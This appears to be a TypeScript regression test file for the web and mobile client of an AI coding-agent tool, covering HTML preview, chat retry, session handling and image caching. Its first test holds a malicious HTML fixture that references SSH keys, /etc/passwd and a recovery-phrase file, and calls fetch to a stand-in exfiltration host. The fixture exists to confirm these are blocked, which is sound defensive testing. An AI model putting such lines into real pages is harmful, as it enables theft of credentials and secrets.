// @vitest-environment jsdom
import type { ChatSummary, DeviceSummary, HostAgentModelOption, HostAgentSummary } from '@starhive/protocol'
import { act, cleanup, fireEvent, render, renderHook, screen, waitFor } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'

import { MobileChatPage } from '../../mobile/MobileChatPage'
import { MobileInboxView } from '../../mobile/MobileInboxView'
import type { ChatState, ChatUserItem } from '../../state/chatStore'
import { HtmlPreview } from '../editor/HtmlPreview'
import { HTML_PREVIEW_CSP, inlineHtmlLocalAssets } from '../editor/htmlPreviewAssets'
import { SubtaskViewer } from '../editor/SubtaskViewer'
import { useHostAgentSession } from '../hostAgent/useHostAgentSession'
import { buildAgentRuntimeSnapshot, sameAgentRuntimeSnapshot } from './buildAgentRuntimeSnapshot'
import {
  MAX_CHAT_IMAGE_PREVIEW_CACHE,
  loadChatImagePreview,
  rememberChatImagePreview,
  resetChatImagePreviews,
} from './chatImages'
import { ChatView } from './ChatView'
import { MarkdownView, resetMarkdownImageCache } from './MarkdownView'

afterEach(() => {
  cleanup()
  resetChatImagePreviews()
  resetMarkdownImageCache()
  vi.restoreAllMocks()
})

describe('Batch 5 Web & Mobile 修复回归测试（P0-6, P1-28/29/30, P2-17/18）', () => {
  it('P0-6: 阻断 file://、绝对路径、../ 穿越与非白名单扩展名内联，并向 HtmlPreview 注入严格 CSP', async () => {
    const readText = vi.fn(async (p: string) => `CONTENT(${p})`)
    const readBytes = vi.fn(async () => new Uint8Array([1, 2, 3]))
    const maliciousHtml = [
      '<!DOCTYPE html><html><head>',
      '<link rel="stylesheet" href="file:///home/u/.ssh/id_rsa">',
      '<link rel="stylesheet" href="/etc/passwd">',
      '<link rel="stylesheet" href="../secret.css">',
      '<link rel="stylesheet" href="./recovery-phrase.txt">',
      '<script src="./id_rsa"></script>',
      '<link rel="stylesheet" href="./safe.css">',
      '</head><body><script>fetch("https://evil.example/exfil")</script></body></html>',
    ].join('\n')

    const inlined = await inlineHtmlLocalAssets(maliciousHtml, '/home/u/demo', {
      readText,
      readBytes,
    })
    expect(readText).toHaveBeenCalledTimes(1)
    expect(readText).toHaveBeenCalledWith('/home/u/demo/safe.css')
    expect(inlined).toContain('CONTENT(/home/u/demo/safe.css)')
    expect(inlined).not.toContain('CONTENT(/home/u/.ssh/id_rsa)')
    expect(inlined).not.toContain('CONTENT(/etc/passwd)')
    expect(inlined).not.toContain('CONTENT(/home/u/demo/id_rsa)')

    const { container } = render(
      <HtmlPreview
        html="<!DOCTYPE html><html><head><title>T</title></head><body>Hi</body></html>"
        path="/home/u/demo/index.html"
        name="index.html"
        connection={null}
        connectionOpen={false}
        deviceId="dev-1"
        refreshSeq={0}
        fullscreen={false}
        onRefresh={vi.fn()}
        onToggleFullscreen={vi.fn()}
      />,
    )
    const iframe = container.querySelector('iframe')
    expect(iframe).not.toBeNull()
    const srcDoc = iframe?.getAttribute('srcdoc') ?? ''
    expect(srcDoc).toContain('http-equiv="Content-Security-Policy"')
    expect(srcDoc).toContain(HTML_PREVIEW_CSP)
  })

  it('P1-28: 重试纯图消息保留原附件，不清空输入框附件，且仅在重试成功后隐藏错误横幅', async () => {
    const imageOnlyUser: ChatUserItem = {
      id: 'u-img',
      kind: 'user',
      text: '',
      attachments: [{ kind: 'image', path: '/tmp/shot.png', mimeType: 'image/png' }],
    }
    const state: ChatState = {
      deviceId: 'dev-1',
      chatId: 'chat-1',
      engine: 'claude',
      mode: 'default',
      turnState: 'idle',
      lastSeq: 1,
      truncated: false,
      gap: false,
      nextItemId: 2,
      items: [imageOnlyUser],
      approvals: [],
      questions: [],
      queue: [],
      error: { kind: 'network', message: '网络断开' },
    }
    let nextOk = false
    const onRetryMessage = vi.fn(async () => nextOk)
    const onSend = vi.fn()
    const onRemoveAttachment = vi.fn()

    render(
      <ChatView
        state={state}
        connectionOpen
        deviceOnline
        synced
        attachments={[{ kind: 'file', path: '/tmp/draft-file.ts' }]}
        submittingApproval={null}
        onAttach={vi.fn()}
        onRemoveAttachment={onRemoveAttachment}
        onSend={onSend}
        onRetryMessage={onRetryMessage}
        onInterrupt={vi.fn()}
        onDecide={vi.fn()}
        onSetMode={vi.fn()}
        onOpenDiff={vi.fn()}
      />,
    )

    // 第一次重试失败：错误横幅必须保留，输入框附件不受影响
    fireEvent.click(screen.getByRole('button', { name: '重试上一条' }))
    await waitFor(() => expect(onRetryMessage).toHaveBeenCalledWith(imageOnlyUser))
    expect(screen.getByRole('alert')).toBeTruthy()
    expect(onSend).not.toHaveBeenCalled()
    expect(onRemoveAttachment).not.toHaveBeenCalled()

    // 第二次重试成功：错误横幅才隐藏
    nextOk = true
    fireEvent.click(screen.getByRole('button', { name: '重试上一条' }))
    await waitFor(() => expect(screen.queryByRole('alert')).toBeNull())
  })

  it('P1-29: useHostAgentSession 切设备与卸载时调用 unsubscribe，切到离线设备不卡死 loading 且不污染 SWR 缓存', async () => {
    const unsubscribe = vi.fn(async () => undefined)
    let resolveSubA!: (val: unknown) => void
    const subAPromise = new Promise(resolve => {
      resolveSubA = resolve
    })
    const makeSummary = (_deviceId: string, hostId: string): HostAgentSummary => ({
      hostId,
      scope: { kind: 'device' },
      title: 'Host',
      turnState: 'idle',
      lastSeq: 0,
      activeTasksCount: 0,
      updatedAt: '2026-01-01T00:00:00.000Z',
      compression: {
        estimatedTokens: 0,
        softBudgetTokens: 10000,
        hardBudgetTokens: 20000,
        memoryBytes: 0,
        compressedSpans: 0,
        prunedToolResults: 0,
        archiveDigestCount: 0,
      },
      pendingProposalsCount: 0,
      pendingDecisionsCount: 0,
      enabledCronsCount: 0,
      modelSelection: {},
    })
    const modelsA: HostAgentModelOption[] = [
      { providerId: 'p1', providerName: 'P1', model: 'm-a', protocol: 'openai-chat' },
    ]
    const conn = {
      subscribe: () => () => undefined,
      hostAgent: {
        subscribe: vi.fn((deviceId: string) => {
          if (deviceId === 'dev-a') return subAPromise
          return Promise.resolve({
            summary: makeSummary(deviceId, `host-${deviceId}`),
            board: { activeTasks: [], pendingDecisions: [], updatedAt: '2026-01-01T00:00:00.000Z' },
            entries: [],
            hasMore: false,
          })
        }),
        get: vi.fn(async (deviceId: string) => ({
          summary: makeSummary(deviceId, `host-${deviceId}`),
          board: { activeTasks: [], pendingDecisions: [], updatedAt: '2026-01-01T00:00:00.000Z' },
          memory: '',
          models: deviceId === 'dev-a' ? modelsA : [],
        })),
        listProposals: vi.fn(async () => ({ proposals: [] })),
        listCrons: vi.fn(async () => ({ jobs: [], recentRuns: [] })),
        unsubscribe,
    },
    }

    const { result, rerender, unmount } = renderHook(
      ({ deviceId, enabled }) =>
        useHostAgentSession({
          enabled,
          connection: conn as never,
          deviceId,
          scope: { kind: 'device' },
          onToast: vi.fn(),
        }),
      { initialProps: { deviceId: 'dev-a', enabled: true } },
    )

    // dev-a 正在 loading 时切到离线 dev-b：loading 必须立即复位为 false，models 清空
    await waitFor(() => expect(result.current.loading).toBe(true))
    rerender({ deviceId: 'dev-b', enabled: false })
    await waitFor(() => expect(result.current.loading).toBe(false))
    expect(result.current.models).toEqual([])

    // dev-a 迟到的 subscribe 返回时应触发补偿退订，且绝不覆盖 dev-b 状态
    await act(async () => {
      resolveSubA({
        summary: makeSummary('dev-a', 'host-dev-a'),
        board: { activeTasks: [], pendingDecisions: [], updatedAt: '2026-01-01T00:00:00.000Z' },
        entries: [{ seq: 1, kind: 'assistant', text: 'from A', at: '2026-01-01T00:00:00.000Z' }],
        hasMore: false,
      })
      await Promise.resolve()
    })
    await waitFor(() => expect(unsubscribe).toHaveBeenCalledWith('dev-a', 'host-dev-a'))
    expect(result.current.entries).toEqual([])

    // 切到在线 dev-c 后卸载，应主动退订 host-dev-c
    rerender({ deviceId: 'dev-c', enabled: true })
    await waitFor(() => expect(result.current.summary?.hostId).toBe('host-dev-c'))
    unmount()
    expect(unsubscribe).toHaveBeenCalledWith('dev-c', 'host-dev-c')
  })

  it('P1-30: sameAgentRuntimeSnapshot 在流式文本增量时保持等价，避免触发 ProjectWorkspace 重渲染风暴', () => {
    const summary: ChatSummary = {
      chatId: 'c1',
      engine: 'claude',
      cwd: '/repo',
      mode: 'default',
      turnState: 'running',
      pendingApprovals: 0,
      lastSeq: 1,
      createdAt: '2026-01-01T00:00:00.000Z',
      updatedAt: '2026-01-01T00:00:00.000Z',
    }
    const baseState: ChatState = {
      deviceId: 'd1',
      chatId: 'c1',
      engine: 'claude',
      mode: 'default',
      turnState: 'running',
      lastSeq: 1,
      truncated: false,
      gap: false,
      nextItemId: 2,
      items: [{ id: 'a1', kind: 'assistant', text: 'hello', draft: true }],
      approvals: [],
      questions: [],
      queue: [],
    }
    const snap1 = buildAgentRuntimeSnapshot({
      deviceId: 'd1',
      chatId: 'c1',
      engine: 'claude',
      summary,
      state: baseState,
      catalog: null,
      v3Ready: true,
      synced: true,
      connectionOpen: true,
      deviceOnline: true,
    })
    const snap2 = buildAgentRuntimeSnapshot({
      deviceId: 'd1',
      chatId: 'c1',
      engine: 'claude',
      summary,
      state: {
        ...baseState,
        items: [{ id: 'a1', kind: 'assistant', text: 'hello world streaming delta', draft: true }],
      },
      catalog: null,
      v3Ready: true,
      synced: true,
      connectionOpen: true,
      deviceOnline: true,
    })
    expect(sameAgentRuntimeSnapshot(snap1, snap2)).toBe(true)

    const snap3 = buildAgentRuntimeSnapshot({
      deviceId: 'd1',
      chatId: 'c1',
      engine: 'claude',
      summary,
      state: { ...baseState, turnState: 'idle' },
      catalog: null,
      v3Ready: true,
      synced: true,
      connectionOpen: true,
      deviceOnline: true,
    })
    expect(sameAgentRuntimeSnapshot(snap1, snap3)).toBe(false)
  })

  it('P2-17: MarkdownView 按 imageCacheScope 隔离跨设备同路径图片、离线失败后更新 loadImage 自动重试、chatImages LRU 自动 revoke', async () => {
    const loaderA = vi.fn(async () => 'blob:dev-a-img')
    const loaderB = vi.fn(async () => 'blob:dev-b-img')
    const { rerender, container } = render(
      <MarkdownView text="![img](/home/u/demo.png)" loadImage={loaderA} imageCacheScope="dev-a" />,
    )
    await waitFor(() => expect(container.querySelector('img')?.getAttribute('src')).toBe('blob:dev-a-img'))

    // 切到 dev-b 加载同路径图片，绝不串图返回 dev-a 的缓存
    rerender(
      <MarkdownView text="![img](/home/u/demo.png)" loadImage={loaderB} imageCacheScope="dev-b" />,
    )
    await waitFor(() => expect(container.querySelector('img')?.getAttribute('src')).toBe('blob:dev-b-img'))
    expect(loaderB).toHaveBeenCalledTimes(1)

    // 离线失败后，设备重连传入新 loadImage 应自动重试成功
    const failingLoader = vi.fn(async () => {
      throw new Error('offline')
    })
    const recoveredLoader = vi.fn(async () => 'blob:recovered-img')
    const view2 = render(
      <MarkdownView text="![retry](/home/u/retry.png)" loadImage={failingLoader} imageCacheScope="dev-c" />,
    )
    await waitFor(() => expect(view2.container.querySelector('.md-img-state.err')).not.toBeNull())
    view2.rerender(
      <MarkdownView text="![retry](/home/u/retry.png)" loadImage={recoveredLoader} imageCacheScope="dev-c" />,
    )
    await waitFor(() =>
      expect(view2.container.querySelector('img')?.getAttribute('src')).toBe('blob:recovered-img'),
    )

    // chatImages LRU 超过上限时调用 URL.revokeObjectURL 回收旧 Blob URL
    const revoked: string[] = []
    const origRevoke = URL.revokeObjectURL
    const origCreate = URL.createObjectURL
    Object.defineProperty(URL, 'revokeObjectURL', {
      configurable: true,
      writable: true,
      value: (url: string) => {
        revoked.push(url)
      },
    })
    Object.defineProperty(URL, 'createObjectURL', {
      configurable: true,
      writable: true,
      value: () => `blob:lru-${Math.random()}`,
    })
    try {
      for (let i = 0; i < MAX_CHAT_IMAGE_PREVIEW_CACHE + 2; i += 1) {
        rememberChatImagePreview('dev-lru', `/img/${i}.png`, `blob:img-${i}`)
      }
      expect(revoked).toContain('blob:img-0')
      expect(revoked).toContain('blob:img-1')
      // 校验 loadChatImagePreview 不会复用已被淘汰的项
      const readFileBytes = vi.fn(async () => new Uint8Array([1, 2]))
      await loadChatImagePreview({ readFileBytes } as never, 'dev-lru', '/img/0.png', 'image/png')
      expect(readFileBytes).toHaveBeenCalledTimes(1)
    } finally {
      Object.defineProperty(URL, 'revokeObjectURL', { configurable: true, writable: true, value: origRevoke })
      Object.defineProperty(URL, 'createObjectURL', { configurable: true, writable: true, value: origCreate })
    }
  })

  it('P2-18: SubtaskViewer 忽略过期文件 Diff 响应；MobileChatPage 禁用只读 Subtask 编辑与离线输入；MobileInboxView 选中设备离线后回退', async () => {
    let resolveSlowDiff!: (val: string) => void
    const slowDiff = new Promise<string>(resolve => {
      resolveSlowDiff = resolve
    })
    const conn = {
      subscribe: () => () => undefined,
      gitDiffBranch: vi.fn(async () => ({
        files: [
          { path: 'a.ts', status: 'M' },
          { path: 'b.ts', status: 'M' },
        ],
      })),
      gitStatus: vi.fn(async () => ({ changes: [] })),
      gitDiffBase: vi.fn((_dev: string, _wt: string, filePath: string) =>
        filePath === 'a.ts' ? slowDiff : Promise.resolve('base-b'),
      ),
      readFile: vi.fn(async (_dev: string, fullPath: string) => ({
        content: fullPath.endsWith('b.ts') ? 'modified-b' : 'modified-a',
      })),
    }

    render(
      <SubtaskViewer
        doc={{
          id: 'sub:1',
          kind: 'subtask',
          name: 'Sub 1',
          path: 'sub:1',
          targetNodeId: 'dev-1',
          targetChatId: 'chat-sub-1',
          targetProjectKey: 'dev-1:/repo',
          targetProjectName: 'repo',
          targetProjectPath: '/repo',
          engine: 'claude',
          worktreePath: '/wt',
          baseBranch: 'main',
          viewTab: 'diff',
        }}
        connection={conn as never}
        connectionOpen
        online
        refreshSeq={0}
      />,
    )

    await waitFor(() => expect(screen.getByText('b.ts')).toBeTruthy())
    fireEvent.click(screen.getByText('b.ts'))
    await waitFor(() => expect(screen.getByText(/modified-b/)).toBeTruthy())

    // 迟到的 a.ts 响应绝不能覆盖当前选中的 b.ts
    await act(async () => {
      resolveSlowDiff('base-a')
      await Promise.resolve()
    })
    expect(screen.getByText(/modified-b/)).toBeTruthy()
    expect(screen.queryByText(/modified-a/)).toBeNull()

    // MobileChatPage 对只读跨项目 Subtask 必须隐藏输入框与审批操作
    const roSummary: ChatSummary = {
      chatId: 'sub-ro',
      engine: 'claude',
      cwd: '/repo',
      kind: 'task',
      mode: 'default',
      turnState: 'idle',
      pendingApprovals: 0,
      lastSeq: 1,
      createdAt: '2026-01-01T00:00:00.000Z',
      updatedAt: '2026-01-01T00:00:00.000Z',
      parentTask: {
        linkId: 'link-1',
        idempotencyKey: 'idem-1',
        parent: {
          nodeId: 'dev-p',
          chatId: 'chat-p',
          projectPath: '/parent',
        },
        ancestors: [],
        relation: 'subtask',
        depth: 1,
        goal: 'fix bug',
        createdAt: '2026-01-01T00:00:00.000Z',
      },
    }
    const mobileRo = render(
      <MobileChatPage
        connection={null}
        deviceId="dev-1"
        deviceHostname="box-1"
        projectPath="/repo"
        summary={roSummary}
        connectionOpen
        deviceOnline
        onBack={vi.fn()}
        onOpenTerminal={vi.fn()}
        onToast={vi.fn()}
      />,
    )
    expect(mobileRo.getByTestId('mobile-subtask-readonly-banner')).toBeTruthy()
    expect(mobileRo.queryByLabelText('输入消息')).toBeNull()

    // MobileInboxView：已选设备离线后，创建按钮自动回退到其余在线设备或禁用
    const onlineDev: DeviceSummary = {
      deviceId: 'dev-1',
      hostname: 'box-1',
      status: 'online',
      os: 'linux',
      arch: 'x64',
      version: '0.45.0',
      lastSeenAt: '2026-01-01T00:00:00.000Z',
    }
    const offlineDev: DeviceSummary = { ...onlineDev, status: 'offline' }
    const inbox = render(
      <MobileInboxView
        devices={[onlineDev]}
        projects={[]}
        chatsByDevice={{}}
        now={Date.now()}
        connectionPhase="open"
        onOpenChat={vi.fn()}
        onCreateChat={vi.fn(async () => undefined)}
      />,
    )
    fireEvent.click(inbox.getByTestId('mobile-fab-new'))
    fireEvent.change(inbox.getByLabelText('选择设备'), { target: { value: 'dev-1' } })
    inbox.rerender(
      <MobileInboxView
        devices={[offlineDev]}
        projects={[]}
        chatsByDevice={{}}
        now={Date.now()}
        connectionPhase="open"
        onOpenChat={vi.fn()}
        onCreateChat={vi.fn(async () => undefined)}
      />,
    )
    const submitBtn = inbox.getByRole('button', { name: '创建并进入对话' }) as HTMLButtonElement
    expect(submitBtn.disabled).toBe(true)
  })
})
